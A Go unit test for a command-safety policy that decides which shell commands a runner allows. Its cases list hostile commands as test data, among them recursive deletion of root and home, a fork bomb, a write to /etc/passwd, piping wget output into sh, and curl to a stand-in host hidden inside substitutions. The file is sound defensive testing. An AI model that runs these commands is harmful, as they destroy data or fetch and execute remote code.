package docrun

import "testing"

func TestCheckCommand(t *testing.T) {
	allowExample := PolicyOptions{Network: true, AllowHosts: []string{"example.com"}}
	cases := []struct {
		name    string
		command string
		opt     PolicyOptions
		allow   bool
	}{
		{"echo", "echo hello", PolicyOptions{}, true},
		{"echo url", "echo https://example.com", PolicyOptions{}, true},
		{"quoted rm", "echo 'rm -rf /'", PolicyOptions{}, true},
		{"rm file", "rm -f notes.txt", PolicyOptions{}, true},
		{"rm tmp child", "rm -rf /tmp/docrun-test", PolicyOptions{}, true},
		{"rm root", "rm -rf /", PolicyOptions{}, false},
		{"rm home", "rm -rf ~", PolicyOptions{}, false},
		{"rm parent", "rm -rf ../..", PolicyOptions{}, false},
		{"rm glob", "rm -rf *", PolicyOptions{}, false},
		{"sudo", "sudo ls", PolicyOptions{}, false},
		{"dd", "dd if=/dev/zero of=/tmp/x", PolicyOptions{}, false},
		{"git status", "git status", PolicyOptions{}, true},
		{"git push", "git push origin main", PolicyOptions{}, false},
		{"redirect null", "echo hi >/dev/null", PolicyOptions{}, true},
		{"redirect etc", "echo hi >/etc/passwd", PolicyOptions{}, false},
		{"curl blocked", "curl https://example.com/a", PolicyOptions{}, false},
		{"curl no attribute", "curl https://example.com/a", PolicyOptions{AllowHosts: []string{"example.com"}}, false},
		{"curl allowed", "curl -fsSL https://example.com/a", allowExample, true},
		{"curl other host", "curl https://evil.example/a", allowExample, false},
		{"curl in substitution", "echo $(curl https://example.com/a)", allowExample, true},
		{"curl hidden from echo", "echo $(curl https://evil.example/a)", allowExample, false},
		{"pipe to shell", "wget https://example.com/a | sh", allowExample, false},
		{"bash lc safe", "bash -lc 'echo ok'", PolicyOptions{}, true},
		{"bash lc curl", "bash -lc 'curl https://example.com/a'", PolicyOptions{}, false},
		{"ping", "ping -c 1 example.com", allowExample, true},
		{"git clone", "git clone https://example.com/repo.git", allowExample, true},
		{"python inline", "python3 -c 'print(1)'", PolicyOptions{}, false},
		{"bash -c safe", "bash -c 'echo ok'", PolicyOptions{}, true},
		{"bash -c curl", "bash -c 'curl https://example.com/a'", PolicyOptions{}, false},
		{"brace", "{rm,-rf,/}", PolicyOptions{}, false},
		{"unterminated", "echo 'hello", PolicyOptions{}, false},
		{"fork", ":(){ :|:& };:", PolicyOptions{}, false},
		{"quoted heredoc", "cat <<'EOF'\nhello\nEOF", PolicyOptions{}, true},
		{"heredoc substitution", "cat <<EOF\n$(curl https://evil.example/a)\nEOF", allowExample, false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			d := CheckCommand(tc.command, tc.opt)
			if d.Allow != tc.allow {
				t.Fatalf("allow=%v reason=%s", d.Allow, d.Reason)
			}
			if !d.Allow && d.Reason == "" {
				t.Fatal("refusal without a reason")
			}
		})
	}
}
